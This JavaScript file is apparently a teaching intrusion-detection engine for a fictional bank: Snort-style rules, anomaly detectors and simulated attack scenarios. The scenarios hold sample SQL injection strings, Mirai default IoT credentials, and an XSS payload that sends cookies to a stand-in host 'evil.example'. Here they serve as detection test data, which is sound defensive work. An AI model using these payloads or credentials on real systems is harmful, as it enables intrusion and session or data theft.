'use strict';
/*
 * ids.js — a small but genuine intrusion-detection engine (report §3.7, Ch15).
 *
 *  - Signature rules (Snort-style, local SIDs 1000001+) match single events or
 *    thresholds over a sliding window: port scans, brute force, credential
 *    stuffing, SQL injection, XSS, IoT Telnet default-credential logins.
 *  - Anomaly rules compare behaviour with a learned baseline: C2 beaconing
 *    (regular intervals), data-exfiltration volume (z-score over a host's
 *    normal outbound bytes) and impossible-travel logins (speed > 900 km/h).
 *
 * Scenario traffic: the scenarios below generate event objects that are replayed
 * through the engine inside this process; no packets are sent on the network.
 * Addresses use RFC 5737 (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24) for
 * "internet" hosts and RFC 1918 for the bank's internal ranges.
 */

const MIN = 60 * 1000;

// ---------------------------------------------------------------- rule catalogue
const RULES = [
  { sid: 1000001, name: 'Port scan (TCP sweep)', type: 'signature', severity: 'medium',
    mitre: { id: 'T1046', name: 'Network Service Discovery', tactic: 'Discovery' },
    snort: 'alert tcp any any -> $HOME_NET any (msg:"NEOM SCAN port sweep"; flags:S; detection_filter:track by_src, count 10, seconds 60; classtype:attempted-recon; sid:1000001; rev:1;)',
    logic: '>= 10 distinct destination ports from one source within 60 s', response: 'block_ip' },
  { sid: 1000002, name: 'Brute force on SSH / admin login', type: 'signature', severity: 'high',
    mitre: { id: 'T1110.001', name: 'Brute Force: Password Guessing', tactic: 'Credential Access' },
    snort: 'alert tcp any any -> $HOME_NET [22,443] (msg:"NEOM AUTH brute force"; flow:to_server; content:"auth-failed"; detection_filter:track by_src, count 5, seconds 60; classtype:attempted-user; sid:1000002; rev:1;)',
    logic: '>= 5 failed logins from one source within 60 s against SSH (22) or /admin', response: 'block_ip' },
  { sid: 1000003, name: 'Successful login after brute force', type: 'signature', severity: 'critical',
    mitre: { id: 'T1078', name: 'Valid Accounts', tactic: 'Initial Access' },
    snort: 'alert tcp any any -> $HOME_NET [22,443] (msg:"NEOM AUTH success after brute force"; flowbits:isset,bruteforce; content:"auth-ok"; classtype:successful-user; sid:1000003; rev:1;)',
    logic: 'a successful login from a source already flagged by SID 1000002', response: 'block_ip' },
  { sid: 1000004, name: 'Credential stuffing (many accounts, one source)', type: 'signature', severity: 'high',
    mitre: { id: 'T1110.004', name: 'Brute Force: Credential Stuffing', tactic: 'Credential Access' },
    snort: 'alert http any any -> $HTTP_SERVERS any (msg:"NEOM AUTH credential stuffing"; http.uri; content:"/netbanking/login"; detection_filter:track by_src, count 5, seconds 60; sid:1000004; rev:1;)',
    logic: 'failed logins for >= 5 different accounts from one source within 60 s', response: 'block_ip' },
  { sid: 1000005, name: 'SQL injection in HTTP request', type: 'signature', severity: 'high',
    mitre: { id: 'T1190', name: 'Exploit Public-Facing Application', tactic: 'Initial Access' },
    snort: 'alert http any any -> $HTTP_SERVERS any (msg:"NEOM WEB SQL injection"; flow:to_server; pcre:"/(union[\\s+]+select|\'\\s*or\\s+\'?1\'?\\s*=\\s*\'?1|sleep\\(|;\\s*drop\\s+table|--\\s*$)/Ui"; classtype:web-application-attack; sid:1000005; rev:2;)',
    logic: 'request URI/body matches SQL injection patterns (UNION SELECT, OR 1=1, SLEEP(), DROP TABLE, trailing comment)', response: 'block_ip' },
  { sid: 1000006, name: 'Cross-site scripting (XSS) payload', type: 'signature', severity: 'medium',
    mitre: { id: 'T1059.007', name: 'Command and Scripting Interpreter: JavaScript', tactic: 'Execution' },
    snort: 'alert http any any -> $HTTP_SERVERS any (msg:"NEOM WEB XSS attempt"; flow:to_server; pcre:"/(<script|onerror\\s*=|onload\\s*=|javascript:)/Ui"; classtype:web-application-attack; sid:1000006; rev:1;)',
    logic: 'request body contains script tags, inline event handlers or javascript: URLs', response: 'block_ip' },
  { sid: 1000007, name: 'IoT Telnet login with default credentials (Mirai)', type: 'signature', severity: 'high',
    mitre: { id: 'T1078.001', name: 'Valid Accounts: Default Accounts', tactic: 'Initial Access' },
    snort: 'alert tcp any any -> $IOT_NET [23,2323] (msg:"NEOM IOT Telnet default-credential login (Mirai)"; flow:to_server,established; content:"root"; content:"xc3511"; sid:1000007; rev:1;)',
    logic: 'Telnet (23/2323) to an IoT VLAN, flagged critical when a default vendor credential succeeds', response: 'quarantine' },
  { sid: 1000008, name: 'C2 beaconing from IoT device', type: 'anomaly', severity: 'critical',
    mitre: { id: 'T1071', name: 'Application Layer Protocol (C2)', tactic: 'Command and Control' },
    snort: '# anomaly: >= 5 connections src->dst with interval jitter < 20% (no Snort equivalent; SIEM correlation rule)',
    logic: '>= 5 outbound connections from one internal host to one external IP at near-regular intervals (jitter < 20%)', response: 'quarantine' },
  { sid: 1000009, name: 'Data exfiltration (outbound volume anomaly)', type: 'anomaly', severity: 'critical',
    mitre: { id: 'T1048', name: 'Exfiltration Over Alternative Protocol', tactic: 'Exfiltration' },
    snort: '# anomaly: outbound bytes per host per 10 min > baseline mean + 3σ and > 50 MB (NetFlow / VPC Flow Logs)',
    logic: "outbound bytes in 10 min exceed the host's baseline mean + 3 standard deviations (and 50 MB)", response: 'block_ip' },
  { sid: 1000010, name: 'Impossible travel login', type: 'anomaly', severity: 'high',
    mitre: { id: 'T1078', name: 'Valid Accounts', tactic: 'Defense Evasion' },
    snort: '# anomaly: consecutive successful logins for one user imply travel faster than 900 km/h (IdP logs)',
    logic: 'two successful logins for one user that would need travel faster than 900 km/h', response: 'revoke_sessions' },
];
const RULE_BY_SID = Object.fromEntries(RULES.map((r) => [r.sid, r]));

// ---------------------------------------------------------------- helpers
const SQLI_RE = /(union[\s+]+(all[\s+]+)?select|'\s*or\s+'?1'?\s*=\s*'?1|\bor\s+1\s*=\s*1\b|sleep\s*\(|;\s*drop\s+table|--\s*$|information_schema)/i;
const XSS_RE = /(<\s*script|onerror\s*=|onload\s*=|javascript:|<\s*svg[^>]*on\w+\s*=)/i;
const DEFAULT_CREDS = [['root', 'xc3511'], ['admin', 'admin'], ['root', 'vizxv'], ['admin', '1234'], ['root', '12345']];
const IOT_ZONES = ['vlan70_cctv', 'vlan80_scanners', 'vlan90_locks', 'vlan95_sensors'];

function haversineKm(a, b) {
  const R = 6371;
  const rad = (d) => (d * Math.PI) / 180;
  const dLat = rad(b.lat - a.lat);
  const dLon = rad(b.lon - a.lon);
  const h = Math.sin(dLat / 2) ** 2 + Math.cos(rad(a.lat)) * Math.cos(rad(b.lat)) * Math.sin(dLon / 2) ** 2;
  return 2 * R * Math.asin(Math.sqrt(h));
}

function isDefaultCred(user, pass) {
  return DEFAULT_CREDS.some(([u, p]) => u === user && p === pass);
}

// ---------------------------------------------------------------- engine
const DEFAULT_BASELINES = {
  // outbound bytes per 10 minutes, learned from normal weeks
  default: { mean: 5e6, std: 2e6 },
  '10.20.20.31': { mean: 3e6, std: 1.5e6 }, // support-pc-07
  '10.0.2.15': { mean: 20e6, std: 6e6 }, // app container (talks to gateway)
};

class IdsEngine {
  constructor({ baselines = DEFAULT_BASELINES, cooldownMs = 10 * MIN } = {}) {
    this.baselines = baselines;
    this.cooldownMs = cooldownMs;
    this.reset();
  }

  reset() {
    this.scan = new Map(); // src -> [{t,port}]
    this.authFail = new Map(); // src -> [{t,user}]
    this.flagged = new Set(); // srcs flagged for brute force
    this.beacons = new Map(); // src|dst -> [t]
    this.bytes = new Map(); // src -> [{t,bytes}]
    this.lastLogin = new Map(); // user -> {t, geo, ip}
    this.cool = new Map(); // sid|key -> t
    this.stats = { events: 0, alerts: 0 };
  }

  _fire(sid, key, ev, detail, extra = {}) {
    const ck = `${sid}|${key}`;
    const last = this.cool.get(ck);
    if (last != null && ev.t - last < this.cooldownMs) return null;
    this.cool.set(ck, ev.t);
    const r = RULE_BY_SID[sid];
    this.stats.alerts += 1;
    return {
      sid, rule: r.name, type: r.type, severity: extra.severity || r.severity,
      mitre_id: r.mitre.id, mitre_name: r.mitre.name, tactic: r.mitre.tactic,
      src_ip: ev.src_ip || null, dst_ip: ev.dst_ip || null,
      target: ev.target || ev.dst_zone || null, t: ev.t, detail,
      response: r.response, block_ip: extra.block_ip || ev.src_ip || null,
      device_id: ev.device_id || null, evidence: extra.evidence || null,
    };
  }

  _window(map, key, item, t, spanMs) {
    let arr = map.get(key);
    if (!arr) { arr = []; map.set(key, arr); }
    arr.push(item);
    while (arr.length && t - arr[0].t > spanMs) arr.shift();
    return arr;
  }

  /** Feed one event; returns the alerts it produced (possibly empty). */
  process(ev) {
    this.stats.events += 1;
    const out = [];
    const push = (a) => { if (a) out.push(a); };

    // ---- port scan (distinct ports per source in 60 s)
    if (ev.kind === 'flow' && ev.dst_port != null && ev.syn) {
      const w = this._window(this.scan, ev.src_ip, { t: ev.t, port: ev.dst_port }, ev.t, MIN);
      const ports = new Set(w.map((x) => x.port));
      if (ports.size >= 10) {
        push(this._fire(1000001, ev.src_ip, ev,
          `${ports.size} distinct ports probed on ${ev.dst_ip} in < 60 s (e.g. ${[...ports].slice(0, 8).join(', ')})`,
          { evidence: { ports: [...ports].sort((a, b) => a - b) } }));
      }
    }

    // ---- authentication: brute force, success after brute force, stuffing, impossible travel
    if (ev.kind === 'auth') {
      if (!ev.success) {
        const w = this._window(this.authFail, ev.src_ip, { t: ev.t, user: ev.user }, ev.t, MIN);
        const users = new Set(w.map((x) => x.user));
        if (users.size >= 5) {
          push(this._fire(1000004, ev.src_ip, ev,
            `${w.length} failed logins for ${users.size} different accounts from ${ev.src_ip} at ${ev.target}`,
            { evidence: { accounts: [...users] } }));
        } else if (w.length >= 5 && (ev.dst_port === 22 || /admin/.test(ev.target || ''))) {
          this.flagged.add(ev.src_ip);
          push(this._fire(1000002, ev.src_ip, ev,
            `${w.length} failed logins for "${ev.user}" from ${ev.src_ip} on ${ev.target} within 60 s`));
        }
      } else {
        if (this.flagged.has(ev.src_ip)) {
          push(this._fire(1000003, ev.src_ip, ev,
            `Login for "${ev.user}" SUCCEEDED from ${ev.src_ip} after a brute-force run: treat the account as compromised`));
        }
        if (ev.geo && ev.user) {
          const prev = this.lastLogin.get(ev.user);
          if (prev && prev.geo) {
            const km = haversineKm(prev.geo, ev.geo);
            const hours = Math.max((ev.t - prev.t) / 3600000, 1 / 60);
            const speed = km / hours;
            if (km > 500 && speed > 900) {
              push(this._fire(1000010, ev.user, ev,
                `${ev.user}: ${prev.geo.city} -> ${ev.geo.city} (${Math.round(km)} km) in ${Math.round(hours * 60)} min = ${Math.round(speed)} km/h`,
                { evidence: { from: prev.geo.city, to: ev.geo.city, km: Math.round(km), speed: Math.round(speed) } }));
            }
          }
          this.lastLogin.set(ev.user, { t: ev.t, geo: ev.geo, ip: ev.src_ip });
        }
      }
    }

    // ---- web payload signatures
    if (ev.kind === 'http' && ev.payload) {
      if (SQLI_RE.test(ev.payload)) {
        push(this._fire(1000005, `${ev.src_ip}|${ev.payload}`, ev,
          `SQLi pattern in ${ev.method || 'GET'} ${ev.target}: ${String(ev.payload).slice(0, 90)}`));
      }
      if (XSS_RE.test(ev.payload)) {
        push(this._fire(1000006, `${ev.src_ip}|${ev.payload}`, ev,
          `XSS payload in ${ev.method || 'POST'} ${ev.target}: ${String(ev.payload).slice(0, 90)}`));
      }
    }

    // ---- IoT Telnet / default credentials
    if ((ev.kind === 'flow' || ev.kind === 'auth') && [23, 2323].includes(ev.dst_port) && IOT_ZONES.includes(ev.dst_zone)) {
      const dflt = ev.kind === 'auth' && ev.success && isDefaultCred(ev.user, ev.password);
      if (ev.kind === 'auth') {
        push(this._fire(1000007, `${ev.src_ip}|${ev.dst_ip}|${dflt}`, ev,
          dflt
            ? `Telnet login to ${ev.device_id || ev.dst_ip} SUCCEEDED with vendor default "${ev.user}/${ev.password}": device compromised`
            : `Telnet login attempt to ${ev.device_id || ev.dst_ip} with "${ev.user}" (${ev.success ? 'accepted' : 'rejected'})`,
          { severity: dflt ? 'critical' : 'high', block_ip: ev.src_ip }));
      }
    }

    // ---- C2 beaconing (internal IoT/host -> one external IP at regular intervals)
    if (ev.kind === 'flow' && ev.dst_zone === 'internet' && ev.src_zone && ev.src_zone !== 'internet') {
      const key = `${ev.src_ip}|${ev.dst_ip}`;
      const w = this._window(this.beacons, key, { t: ev.t }, ev.t, 10 * MIN);
      if (w.length >= 5) {
        const gaps = w.slice(1).map((x, i) => x.t - w[i].t);
        const mean = gaps.reduce((a, b) => a + b, 0) / gaps.length;
        const sd = Math.sqrt(gaps.reduce((a, b) => a + (b - mean) ** 2, 0) / gaps.length);
        const jitter = mean ? sd / mean : 1;
        if (jitter < 0.2) {
          push(this._fire(1000008, key, ev,
            `${ev.device_id || ev.src_ip} -> ${ev.dst_ip}:${ev.dst_port} every ~${Math.round(mean / 1000)} s (${w.length} connections, jitter ${(jitter * 100).toFixed(0)}%)`,
            { block_ip: ev.dst_ip, evidence: { interval_s: Math.round(mean / 1000), jitter: Number(jitter.toFixed(3)) } }));
        }
      }
    }

    // ---- exfiltration volume anomaly
    if (ev.kind === 'flow' && ev.bytes_out && ev.dst_zone === 'internet') {
      const w = this._window(this.bytes, ev.src_ip, { t: ev.t, bytes: ev.bytes_out }, ev.t, 10 * MIN);
      const total = w.reduce((a, b) => a + b.bytes, 0);
      const base = this.baselines[ev.src_ip] || this.baselines.default;
      const z = (total - base.mean) / base.std;
      if (z > 3 && total > 50e6) {
        push(this._fire(1000009, ev.src_ip, ev,
          `${ev.host || ev.src_ip} sent ${(total / 1e6).toFixed(0)} MB to ${ev.dst_ip} in 10 min; baseline ${(base.mean / 1e6).toFixed(0)} ± ${(base.std / 1e6).toFixed(1)} MB (z = ${z.toFixed(1)})`,
          { block_ip: ev.dst_ip, evidence: { mb: Math.round(total / 1e6), z: Number(z.toFixed(1)) } }));
      }
    }

    return out;
  }
}

// ---------------------------------------------------------------- attack scenarios
const GEO = {
  bengaluru: { city: 'Bengaluru', country: 'IN', lat: 12.97, lon: 77.59 },
  mumbai: { city: 'Mumbai', country: 'IN', lat: 19.07, lon: 72.88 },
  saopaulo: { city: 'São Paulo', country: 'BR', lat: -23.55, lon: -46.63 },
};

/**
 * Each scenario returns an array of events (t = ms offset from start).
 * ctx.device(id) returns the current IoT device state so the IoT manager's
 * actions (rotate creds, firmware, quarantine) change what happens.
 */
const SCENARIOS = {
  portscan: {
    title: 'Port scan from the internet', chapter: 'Ch12/15', attacker: '203.0.113.66',
    description: 'An external host sweeps 25 TCP ports on the NetBanking edge looking for exposed services.',
    build() {
      const ports = [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445, 993, 1433, 2323, 3306, 3389, 5432, 5900, 6379, 8080, 8443, 9200, 11211, 27017];
      return ports.map((p, i) => ({ t: i * 900, kind: 'flow', syn: true, src_ip: '203.0.113.66', src_zone: 'internet',
        dst_ip: '198.51.100.20', dst_zone: 'cloudfront', target: 'NetBanking edge', proto: 'TCP', dst_port: p }));
    },
  },
  bruteforce: {
    title: 'Brute force on the staff back-office login', chapter: 'Ch15', attacker: '198.51.100.77',
    description: 'Password guessing against the back-office /admin login, ending in one successful guess.',
    build() {
      const pw = ['123456', 'password', 'admin@123', 'NeomBank2026', 'welcome1', 'qwerty', 'Admin#1'];
      const ev = pw.map((p, i) => ({ t: i * 4000, kind: 'auth', success: false, src_ip: '198.51.100.77', src_zone: 'internet',
        dst_ip: '10.0.2.40', dst_zone: 'admin_wms', target: '/admin/login', dst_port: 443, user: 'ops.admin', password: p }));
      ev.push({ t: 31000, kind: 'auth', success: true, src_ip: '198.51.100.77', src_zone: 'internet', dst_ip: '10.0.2.40',
        dst_zone: 'admin_wms', target: '/admin/login', dst_port: 443, user: 'ops.admin', password: 'Summer@2026' });
      return ev;
    },
  },
  stuffing: {
    title: 'Credential stuffing on NetBanking login', chapter: 'Ch15/19', attacker: '203.0.113.140',
    description: 'Leaked user ID/password pairs replayed against the /netbanking/login API (risk R3).',
    build() {
      const users = ['asha.menon', 'vikram.rao', 'neha.gupta', 'ravi.k', 'meera.pillai', 'arjun.m', 'divya.n'];
      return users.map((u, i) => ({ t: i * 2500, kind: 'auth', success: false, src_ip: '203.0.113.140', src_zone: 'internet',
        dst_ip: '198.51.100.20', dst_zone: 'app', target: '/netbanking/login', dst_port: 443, user: u }));
    },
  },
  sqli: {
    title: 'SQL injection against NetBanking and Neom Pay', chapter: 'Ch15/19', attacker: '192.0.2.45',
    description: 'Injection probes in statement and order URLs (risk R5). One normal request is mixed in.',
    build() {
      const p = ["/netbanking/statements?id=12", "/netbanking/statements?id=12' OR '1'='1", "/netbanking/statements?id=12 UNION SELECT card_token,last4 FROM payments--",
        "/pay/orders?id=1;DROP TABLE orders", "/locator?q=Mysuru' AND SLEEP(5)--"];
      return p.map((x, i) => ({ t: i * 3000, kind: 'http', method: 'GET', src_ip: '192.0.2.45', src_zone: 'internet',
        dst_ip: '198.51.100.20', dst_zone: 'app', target: x.split('?')[0], dst_port: 443, payload: x }));
    },
  },
  xss: {
    title: 'Stored XSS in the feedback form', chapter: 'Ch19', attacker: '192.0.2.88',
    description: 'Customer feedback containing a cookie-stealing script and an onerror handler.',
    build() {
      const p = ['The new NetBanking dashboard is much faster, thank you!',
        "<script>fetch('https://evil.example/c?'+document.cookie)</script>",
        '<img src=x onerror=alert(document.domain)>'];
      return p.map((x, i) => ({ t: i * 3000, kind: 'http', method: 'POST', src_ip: '192.0.2.88', src_zone: 'internet',
        dst_ip: '198.51.100.20', dst_zone: 'app', target: '/api/feedback', dst_port: 443, payload: x }));
    },
  },
  mirai: {
    title: 'Mirai-style branch CCTV takeover', chapter: 'Ch10/15', attacker: '203.0.113.23',
    description: 'Telnet default-credential login to branch camera CAM-03, then C2 beaconing. The outcome depends on the device state in Branch & ATM devices.',
    build(ctx = {}) {
      const dev = (ctx.device && ctx.device('CAM-03')) || { id: 'CAM-03', ip: '10.30.70.13', telnet: 1, default_creds: 1, status: 'online' };
      const base = { src_ip: '203.0.113.23', src_zone: 'internet', dst_ip: dev.ip, dst_zone: 'vlan70_cctv',
        dst_port: 23, device_id: dev.id, target: `${dev.id} telnet` };
      const ev = [{ t: 0, kind: 'flow', syn: true, proto: 'TCP', ...base }];
      if (!dev.telnet) {
        ev.push({ t: 500, kind: 'note', note: `${dev.id}: Telnet disabled by firmware ${dev.firmware || ''}; connection refused`, device_id: dev.id });
        return ev;
      }
      ev.push({ t: 1500, kind: 'auth', success: false, user: 'admin', password: 'admin', ...base });
      const compromised = !!dev.default_creds;
      ev.push({ t: 3000, kind: 'auth', success: compromised, user: 'root', password: 'xc3511', ...base });
      if (!compromised) {
        ev.push({ t: 3500, kind: 'note', note: `${dev.id}: default credentials were rotated; login rejected`, device_id: dev.id });
        return ev;
      }
      for (let i = 0; i < 7; i++) {
        ev.push({ t: 6000 + i * 30000, kind: 'flow', proto: 'TCP', src_ip: dev.ip, src_zone: 'vlan70_cctv',
          dst_ip: '198.51.100.99', dst_zone: 'internet', dst_port: 48101, device_id: dev.id, target: 'C2 198.51.100.99', bytes_out: 600 });
      }
      return ev;
    },
  },
  exfil: {
    title: 'Bulk data exfiltration from an operations PC', chapter: 'Ch15/26', attacker: '198.51.100.200',
    description: 'ops-pc-07 uploads ~1.2 GB of customer exports to an unknown host (risk R11). Anomaly detection vs. a 3 MB baseline.',
    build() {
      // irregular upload times (a person dragging folders), so this is not mistaken for a beacon
      const at = [0, 30000, 95000, 120000, 200000, 230000, 310000, 330000];
      return at.map((t) => ({ t, kind: 'flow', proto: 'TCP', src_ip: '10.20.20.31',
        src_zone: 'vlan20_support', host: 'ops-pc-07', dst_ip: '198.51.100.200', dst_zone: 'internet', dst_port: 443,
        target: 'unknown file-share 198.51.100.200', bytes_out: 150e6 }));
    },
  },
  travel: {
    title: 'Impossible-travel login (treasury user)', chapter: 'Ch15', attacker: '203.0.113.201',
    description: 'treasury.dealer signs in from Bengaluru, then 40 minutes later from São Paulo.',
    build() {
      const u = 'treasury.dealer@neombank.in';
      return [
        { t: 0, kind: 'auth', success: true, user: u, src_ip: '10.20.10.44', src_zone: 'vlan10_staff', dst_zone: 'saas', target: 'Microsoft 365 SSO', geo: GEO.bengaluru },
        { t: 40 * MIN, kind: 'auth', success: true, user: u, src_ip: '203.0.113.201', src_zone: 'internet', dst_zone: 'saas', target: 'Microsoft 365 SSO', geo: GEO.saopaulo },
      ];
    },
  },
  benign: {
    title: 'Normal business traffic (false-positive check)', chapter: 'Ch15', attacker: null,
    description: 'Customers using NetBanking, a staff login and alarm telemetry: the engine should stay quiet.',
    build() {
      return [
        { t: 0, kind: 'http', method: 'GET', src_ip: '192.0.2.10', src_zone: 'internet', dst_ip: '198.51.100.20', dst_zone: 'app', target: '/netbanking/accounts', dst_port: 443, payload: '/netbanking/accounts?view=summary' },
        { t: 2000, kind: 'http', method: 'POST', src_ip: '192.0.2.11', src_zone: 'internet', dst_ip: '198.51.100.20', dst_zone: 'app', target: '/api/feedback', dst_port: 443, payload: 'Quick UPI refund, thanks' },
        { t: 4000, kind: 'auth', success: true, user: 'asha.menon', src_ip: '192.0.2.12', src_zone: 'internet', dst_zone: 'app', target: '/netbanking/login', dst_port: 443, geo: GEO.bengaluru },
        { t: 6000, kind: 'flow', proto: 'TCP', src_ip: '10.30.95.10', src_zone: 'vlan95_sensors', dst_ip: '10.0.9.5', dst_zone: 'aws_iot_core', dst_port: 8883, target: 'AWS IoT Core', bytes_out: 2048 },
        { t: 8000, kind: 'flow', proto: 'TCP', src_ip: '10.0.2.15', src_zone: 'app', dst_ip: '198.51.100.30', dst_zone: 'internet', dst_port: 443, target: 'card network', bytes_out: 40000 },
      ];
    },
  },
};

module.exports = { RULES, RULE_BY_SID, IdsEngine, SCENARIOS, haversineKm, SQLI_RE, XSS_RE, DEFAULT_BASELINES, GEO, IOT_ZONES, isDefaultCred };
